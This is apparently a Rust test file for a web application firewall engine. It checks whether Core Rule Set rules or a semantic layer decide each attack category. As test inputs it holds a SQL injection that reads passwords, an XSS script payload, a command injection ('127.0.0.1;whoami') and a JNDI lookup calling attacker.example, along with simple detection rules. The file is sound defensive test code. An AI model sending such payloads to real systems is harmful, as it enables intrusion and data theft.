//! Who decides each attack category: the rule set by default, the semantic
//! layer once a category is switched. The default must be exactly what the
//! engine did before categories had a source; a switched category must lose
//! its rules and not lose its detection.

use std::path::{Path, PathBuf};

use mxwaf_engine::{
    released_by, Action, Category, Cause, DataFile, Kind, Layer, Mode, Policy, Request, RuleSet,
    Semantic, SemanticExclusion, SourceFile, TruncatedBody, Waf,
};

/// Rules at the Core Rule Set's ids for two categories, scoring the way it does.
const RULES: &str = "\
SecAction \"id:900990,phase:1,pass,nolog,setvar:tx.score=0\"\n\
SecRule ARGS \"@contains union\" \"id:942100,phase:2,pass,t:none,t:lowercase,msg:'SQLi',severity:CRITICAL,tag:'attack-sqli',setvar:tx.score=+5\"\n\
SecRule ARGS \"@contains <script\" \"id:941100,phase:2,pass,t:none,t:lowercase,msg:'XSS',severity:CRITICAL,tag:'attack-xss',setvar:tx.score=+5\"\n\
SecRule TX:score \"@ge 5\" \"id:949110,phase:2,deny,status:403,msg:'Score'\"\n";

fn waf() -> Waf {
    let sources = [SourceFile {
        name: "test.conf",
        text: RULES,
    }];
    Waf::new(RuleSet::compile(&sources, &[]).expect("rules load"))
}

fn get(uri: &str) -> Request {
    Request {
        method: b"GET".to_vec(),
        uri: uri.as_bytes().to_vec(),
        protocol: b"HTTP/1.1".to_vec(),
        headers: vec![(b"Host".to_vec(), b"example.com".to_vec())],
        ..Request::default()
    }
}

/// The 0.1 setting for the rules' categories: rules block, the semantic
/// layer records.
fn rules_block() -> Policy {
    Policy {
        mode: Mode::Block,
        semantic: Semantic::Record,
        ..Policy::default()
    }
}

fn switched(categories: &[Category]) -> Policy {
    Policy {
        semantic_categories: categories.to_vec(),
        ..rules_block()
    }
}

fn rule_ids(decision: &mxwaf_engine::Decision) -> Vec<&str> {
    decision
        .signals
        .iter()
        .filter(|s| s.layer == Layer::Rules)
        .map(|s| s.id.as_str())
        .collect()
}

const SQLI: &str = "/?q=1%27%20union%20select%20password%20from%20users--";
const XSS: &str = "/?q=%3Cscript%3Ealert(1)%3C/script%3E";

#[test]
fn by_default_the_rules_decide_every_category() {
    let waf = waf();
    let decision = waf.inspect(&get(SQLI), &rules_block());
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 949110 }));
    assert!(rule_ids(&decision).contains(&"942100"));
}

#[test]
fn a_switched_category_loses_its_rules_and_keeps_its_detection() {
    let waf = waf();
    let policy = switched(&[Category::Sqli]);
    let decision = waf.inspect(&get(SQLI), &policy);
    // Blocked by the semantic layer although it is set to record: that is
    // for the categories the rules decide.
    assert_eq!(decision.cause, Some(Cause::Semantic { kind: Kind::Sqli }));
    assert_eq!(decision.action, Action::Block { status: 403 });
    assert!(!rule_ids(&decision).contains(&"942100"));
    assert!(decision.attack.points >= 5);
    // What only the rule saw is no longer seen: the word alone does nothing.
    let word = get("/?q=trade%20union%20news");
    assert_eq!(
        waf.inspect(&word, &rules_block()).cause,
        Some(Cause::Rule { rule_id: 949110 })
    );
    assert_eq!(waf.inspect(&word, &policy).action, Action::Allow);
    // The other categories are the rules' still.
    let decision = waf.inspect(&get(XSS), &policy);
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 949110 }));
    assert!(rule_ids(&decision).contains(&"941100"));
}

#[test]
fn observe_mode_says_what_a_switched_category_would_do() {
    let policy = Policy {
        mode: Mode::Observe,
        ..switched(&[Category::Sqli])
    };
    let decision = waf().inspect(&get(SQLI), &policy);
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(decision.verdict, Action::Block { status: 403 });
    assert_eq!(decision.cause, Some(Cause::Semantic { kind: Kind::Sqli }));
}

#[test]
fn with_the_layer_off_it_still_runs_for_the_categories_it_decides() {
    let policy = Policy {
        semantic: Semantic::Off,
        ..switched(&[Category::Sqli])
    };
    let waf = waf();
    assert_eq!(
        waf.inspect(&get(SQLI), &policy).cause,
        Some(Cause::Semantic { kind: Kind::Sqli })
    );
    // Nothing about the kinds it was switched off for.
    let decision = waf.inspect(&get(XSS), &policy);
    assert!(!decision
        .signals
        .iter()
        .any(|s| s.layer == Layer::Semantic && s.category.as_deref() == Some("xss")));
}

#[test]
fn exclusions_of_the_semantic_layer_still_hold() {
    let policy = Policy {
        semantic_exclusions: vec![SemanticExclusion {
            kind: Kind::Sqli,
            collection: "ARGS".to_string(),
            name: "q".to_string(),
        }],
        ..switched(&[Category::Sqli])
    };
    let decision = waf().inspect(&get(SQLI), &policy);
    assert_eq!(decision.action, Action::Allow);
    assert!(decision
        .signals
        .iter()
        .any(|s| s.id == "semantic-held-back"));
}

#[test]
fn a_category_without_an_analyzer_cannot_be_switched() {
    for categories in [
        vec![Category::Ssrf],
        vec![Category::PhpJava],
        vec![Category::Sqli, Category::Sqli],
    ] {
        let decision = waf().inspect(&get("/?q=hello"), &switched(&categories));
        assert_eq!(decision.cause, Some(Cause::InvalidPolicy), "{categories:?}");
    }
}

#[test]
fn what_the_layer_could_not_finish_goes_by_the_policy_on_truncation() {
    let waf = waf();
    let huge = format!(
        "/?a={}&q={}",
        "a".repeat((512 << 10) - 4096),
        "b".repeat(20 << 10)
    );
    let refuse = Policy {
        truncated_body: TruncatedBody::Block,
        ..switched(&[Category::Sqli])
    };
    assert_eq!(
        waf.inspect(&get(&huge), &refuse).cause,
        Some(Cause::SemanticIncomplete)
    );
    let prefix = Policy {
        truncated_body: TruncatedBody::InspectPrefix,
        ..switched(&[Category::Sqli])
    };
    let decision = waf.inspect(&get(&huge), &prefix);
    assert_eq!(decision.action, Action::Allow);
    assert!(decision
        .signals
        .iter()
        .any(|s| s.id == "semantic-value-truncated"));
    // Unchanged where no category is switched: recording is recording.
    let decision = waf.inspect(
        &get(&huge),
        &Policy {
            truncated_body: TruncatedBody::Block,
            ..rules_block()
        },
    );
    assert_eq!(decision.action, Action::Allow);
}

fn corpus_dir() -> PathBuf {
    let dir = std::env::var_os("MXWAF_CRS_DIR").map_or_else(
        || Path::new(env!("CARGO_MANIFEST_DIR")).join("../../third_party/coreruleset"),
        PathBuf::from,
    );
    assert!(
        dir.join("rules").is_dir(),
        "Core Rule Set not found at {}; run scripts/fetch-crs.sh",
        dir.display()
    );
    dir
}

fn files(dir: &Path, extension: &str) -> Vec<(String, Vec<u8>)> {
    let mut found: Vec<(String, Vec<u8>)> = std::fs::read_dir(dir.join("rules"))
        .expect("read rules directory")
        .map(|entry| entry.expect("directory entry").path())
        .filter(|path| path.extension().is_some_and(|ext| ext == extension))
        .map(|path| {
            let name = path
                .file_name()
                .expect("file name")
                .to_string_lossy()
                .into_owned();
            (name, std::fs::read(&path).expect("read file"))
        })
        .collect();
    found.sort();
    found
}

fn core_rule_set() -> RuleSet {
    let dir = corpus_dir();
    let setup = std::fs::read(dir.join("crs-setup.conf.example")).expect("read setup file");
    let mut texts = vec![("crs-setup.conf.example".to_string(), setup)];
    texts.extend(files(&dir, "conf"));
    let texts: Vec<(String, String)> = texts
        .into_iter()
        .map(|(name, bytes)| (name, String::from_utf8(bytes).expect("rule file is UTF-8")))
        .collect();
    let sources: Vec<SourceFile> = texts
        .iter()
        .map(|(name, text)| SourceFile { name, text })
        .collect();
    let data_files = files(&dir, "data");
    let data: Vec<DataFile> = data_files
        .iter()
        .map(|(name, content)| DataFile { name, content })
        .collect();
    RuleSet::compile(&sources, &data).expect("the Core Rule Set loads")
}

/// The ranges are written against the pinned rule set; this is where a new
/// release that moves a rule shows up.
#[test]
fn the_ranges_cover_the_rule_sets_injection_rules_and_nothing_that_steers() {
    let inventory = core_rule_set().inventory();
    for rule in &inventory {
        let owners: Vec<Category> = Category::ALL
            .into_iter()
            .filter(|c| c.covers(rule.id))
            .collect();
        // Three protocol rules steer or read only `TX`, and only for rules of
        // their own category: 920539 removes 920540, 921180 and 922110 score
        // what 921170 and 922150 collected. They go together.
        let within = matches!(rule.id, 920539 | 921180 | 922110);
        if !owners.is_empty() {
            assert!(
                !rule.blocks && ((!rule.control && !rule.steers) || within),
                "{} is in {:?} but blocks or steers",
                rule.id,
                owners
            );
        }
        let file = rule.id / 1000;
        let detection = rule.severity.is_some() && rule.id % 1000 >= 100;
        // Every request detection rule has one category, but LDAP (921200),
        // which has none yet and stays loaded whatever is switched.
        if detection && (911..=944).contains(&file) {
            let expected = usize::from(rule.id != 921200);
            assert_eq!(owners.len(), expected, "{} has {:?}", rule.id, owners);
        }
        if file == 921 && detection {
            let splitting = matches!(
                rule.id,
                921110 | 921120 | 921130 | 921150 | 921151 | 921160 | 921190
            );
            assert_eq!(
                owners == [Category::HeaderInjection],
                splitting,
                "{}",
                rule.id
            );
        }
    }
}

#[test]
fn with_the_core_rule_set_a_switched_category_is_decided_by_the_layer() {
    let waf = Waf::new(core_rule_set());
    let policy = Policy {
        variables: vec![
            ("blocking_paranoia_level".to_string(), b"1".to_vec()),
            ("inbound_anomaly_score_threshold".to_string(), b"5".to_vec()),
        ],
        ..rules_block()
    };
    let mut request = get(SQLI);
    request.headers.extend([
        (b"User-Agent".to_vec(), b"Mozilla/5.0".to_vec()),
        (b"Accept".to_vec(), b"text/html".to_vec()),
    ]);
    let by_rules = waf.inspect(&request, &policy);
    assert_eq!(by_rules.cause, Some(Cause::Rule { rule_id: 949110 }));
    assert!(rule_ids(&by_rules).iter().any(|id| id.starts_with("942")));
    let by_layer = waf.inspect(
        &request,
        &Policy {
            semantic_categories: vec![Category::Sqli],
            ..policy
        },
    );
    assert_eq!(by_layer.cause, Some(Cause::Semantic { kind: Kind::Sqli }));
    assert!(!rule_ids(&by_layer).iter().any(|id| id.starts_with("942")));
}

/// What a rule releases is its own category's kinds, by id: the tags it
/// carries (`attack-rce` on Java, Node.js and response rules) say nothing.
#[test]
fn every_rule_releases_only_the_category_of_its_id() {
    for rule in core_rule_set().inventory() {
        let released = released_by(rule.id);
        match Category::of(rule.id) {
            Some(category) => assert!(
                released.iter().all(|kind| category.kinds().contains(kind)),
                "{} releases {released:?} outside {category:?}",
                rule.id
            ),
            None => assert!(released.is_empty(), "{} releases {released:?}", rule.id),
        }
        let tagged_rce = rule.tags.iter().any(|t| t == "attack-rce");
        if tagged_rce && !Category::CommandInjection.covers(rule.id) {
            assert!(!released.contains(&Kind::CommandInjection), "{}", rule.id);
        }
    }
}

/// The rule set loaded as the gateway image has it: crs-setup.conf (with
/// what an installer may add to it), mxwaf-setup.conf, the rules, and
/// mxwaf-defaults.conf.
fn shipped_rule_set(setup_extra: &str) -> RuleSet {
    let dir = corpus_dir();
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../deploy/crs");
    let mut setup = std::fs::read(dir.join("crs-setup.conf.example")).expect("read setup file");
    setup.extend_from_slice(setup_extra.as_bytes());
    let mut texts = vec![
        ("crs-setup.conf".to_string(), setup),
        (
            "mxwaf-setup.conf".to_string(),
            std::fs::read(root.join("mxwaf-setup.conf")).expect("read mxwaf-setup.conf"),
        ),
    ];
    texts.extend(files(&dir, "conf"));
    texts.push((
        "mxwaf-defaults.conf".to_string(),
        std::fs::read(root.join("mxwaf-defaults.conf")).expect("read mxwaf-defaults.conf"),
    ));
    let texts: Vec<(String, String)> = texts
        .into_iter()
        .map(|(name, bytes)| (name, String::from_utf8(bytes).expect("rule file is UTF-8")))
        .collect();
    let sources: Vec<SourceFile> = texts
        .iter()
        .map(|(name, text)| SourceFile { name, text })
        .collect();
    let data_files = files(&dir, "data");
    let data: Vec<DataFile> = data_files
        .iter()
        .map(|(name, content)| DataFile { name, content })
        .collect();
    RuleSet::compile(&sources, &data).expect("the shipped rule set loads")
}

fn with_method(method: &str, uri: &str) -> Request {
    let mut request = browser(uri);
    request.method = method.as_bytes().to_vec();
    request
}

/// mxwaf-setup.conf lets a REST API's PUT, PATCH and DELETE through rule
/// 911100, which the rule set alone scores enough to block; a method outside
/// the list is still scored. An installer's own list (CRS 900200 in
/// crs-setup.conf) is the one that holds, with no signal on every request.
#[test]
fn the_shipped_setup_lets_rest_methods_through_and_yields_to_the_installer() {
    let shipped = Waf::new(shipped_rule_set(""));
    let crs_only = Waf::new(core_rule_set());
    for method in ["PUT", "PATCH", "DELETE"] {
        let request = with_method(method, "/api/v1/items/7");
        let alone = crs_only.inspect(&request, &crs_block());
        assert_eq!(
            alone.cause,
            Some(Cause::Rule { rule_id: 949110 }),
            "{method}"
        );
        assert!(rule_ids(&alone).contains(&"911100"), "{method}");
        let decision = shipped.inspect(&request, &crs_block());
        assert_eq!(decision.action, Action::Allow, "{method}");
        assert!(
            decision.signals.is_empty(),
            "{method}: {:?}",
            decision.signals
        );
    }
    for method in ["TRACE", "PROPFIND", "MOVE"] {
        let decision = shipped.inspect(&with_method(method, "/"), &crs_block());
        assert!(rule_ids(&decision).contains(&"911100"), "{method}");
    }
    let installer = Waf::new(shipped_rule_set(
        "\nSecAction \"id:900200,phase:1,pass,t:none,nolog,setvar:'tx.allowed_methods=GET HEAD POST OPTIONS'\"\n",
    ));
    let decision = installer.inspect(&with_method("PUT", "/api/v1/items/7"), &crs_block());
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 949110 }));
    assert!(rule_ids(&decision).contains(&"911100"));
    let get = installer.inspect(&browser("/api/v1/items/7"), &crs_block());
    assert_eq!(get.action, Action::Allow);
    assert!(get.signals.is_empty(), "{:?}", get.signals);
}

fn crs_block() -> Policy {
    Policy {
        variables: vec![
            ("blocking_paranoia_level".to_string(), b"1".to_vec()),
            ("inbound_anomaly_score_threshold".to_string(), b"5".to_vec()),
        ],
        ..rules_block()
    }
}

fn browser(uri: &str) -> Request {
    let mut request = get(uri);
    request.headers.extend([
        (b"User-Agent".to_vec(), b"Mozilla/5.0".to_vec()),
        (b"Accept".to_vec(), b"text/html".to_vec()),
    ]);
    request
}

fn held(decision: &mxwaf_engine::Decision) -> bool {
    decision
        .signals
        .iter()
        .any(|s| s.id == "semantic-held-back")
}

/// The review's cases (docs: semantic-s0 review, M-2): excluding a rule of
/// another category used to release a switched category's findings.
#[test]
fn excluding_a_rule_of_another_category_releases_nothing_of_a_switched_one() {
    let waf = Waf::new(core_rule_set());
    let command = browser("/?host=127.0.0.1;whoami");
    let switched = Policy {
        semantic_categories: vec![Category::CommandInjection],
        ..crs_block()
    };
    assert_eq!(
        waf.inspect(&command, &switched).cause,
        Some(Cause::Semantic {
            kind: Kind::CommandInjection
        })
    );
    // A Java rule, a Node.js rule, a response rule: all tagged `attack-rce`.
    for id in [944110, 934100, 955100] {
        let policy = Policy {
            excluded_rules: vec![(id, id)],
            ..switched.clone()
        };
        let decision = waf.inspect(&command, &policy);
        assert_eq!(
            decision.cause,
            Some(Cause::Semantic {
                kind: Kind::CommandInjection
            }),
            "excluding {id}"
        );
        assert!(!held(&decision), "excluding {id}");
    }
    // A PHP and Java rule tagged `attack-injection-java` does not release
    // template findings either.
    let lookup = browser("/?q=%24%7Bjndi%3Aldap%3A%2F%2Fattacker.example%2Fa%7D");
    let policy = Policy {
        semantic_categories: vec![Category::TemplateInjection],
        excluded_rules: vec![(944140, 944140)],
        ..crs_block()
    };
    let decision = waf.inspect(&lookup, &policy);
    assert!(!held(&decision), "{:?}", decision.cause);
    assert_eq!(decision.action, Action::Block { status: 403 });
    // Where the rules decide, as before for this kind but no longer across
    // kinds: excluding a Java rule leaves command injection blocking.
    let policy = Policy {
        semantic: Semantic::Block,
        excluded_rules: vec![(944110, 944110)],
        ..crs_block()
    };
    let decision = waf.inspect(&command, &policy);
    assert_eq!(decision.action, Action::Block { status: 403 });
    assert!(!held(&decision));
    // Its own category's rule still releases it: that exclusion says the
    // value is expected here. To be settled before any category is switched
    // by default.
    let sqli = browser(SQLI);
    let policy = Policy {
        semantic_categories: vec![Category::Sqli],
        excluded_rules: vec![(942100, 942100)],
        ..crs_block()
    };
    let decision = waf.inspect(&sqli, &policy);
    assert_eq!(decision.action, Action::Allow);
    assert!(held(&decision));
}
